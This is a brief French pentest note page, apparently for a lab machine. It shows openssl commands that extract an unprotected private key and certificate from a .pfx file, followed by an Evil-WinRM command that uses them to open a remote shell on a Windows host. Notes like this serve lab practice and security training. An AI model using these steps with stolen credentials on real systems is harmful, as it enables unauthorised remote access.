---
icon: windows
---

# Evil-WinRM - openSSL

### **Obtention de la clé privée et du certificat à partir du fichier .PFX**

**Récupération de la clé privée**

```bash
openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out priv-key.pem -nodes
```

<figure><img src="../../.gitbook/assets/image (1632).png" alt=""><figcaption></figcaption></figure>

**Récupération du certificat**

Pour extraire le certificat du fichier **.PFX**, utilise la commande suivante :

```bash
openssl pkcs12 -in legacyy_dev_auth.pfx -nokeys -out certificate.pem
```

<figure><img src="../../.gitbook/assets/image (1633).png" alt=""><figcaption></figcaption></figure>

### **Connexion SSL avec Evil-WinRM en utilisant la clé privée et le certificat**

<figure><img src="../../.gitbook/assets/image (1634).png" alt=""><figcaption></figcaption></figure>

Une fois la clé privée et le certificat extraits, tu peux établir une connexion sécurisée avec **Evil-WinRM** en utilisant les fichiers générés

```bash
evil-winrm -i 10.10.11.152 -c certificate.pem -k priv-key.pem -S
```

<figure><img src="../../.gitbook/assets/image (1635).png" alt=""><figcaption></figcaption></figure>
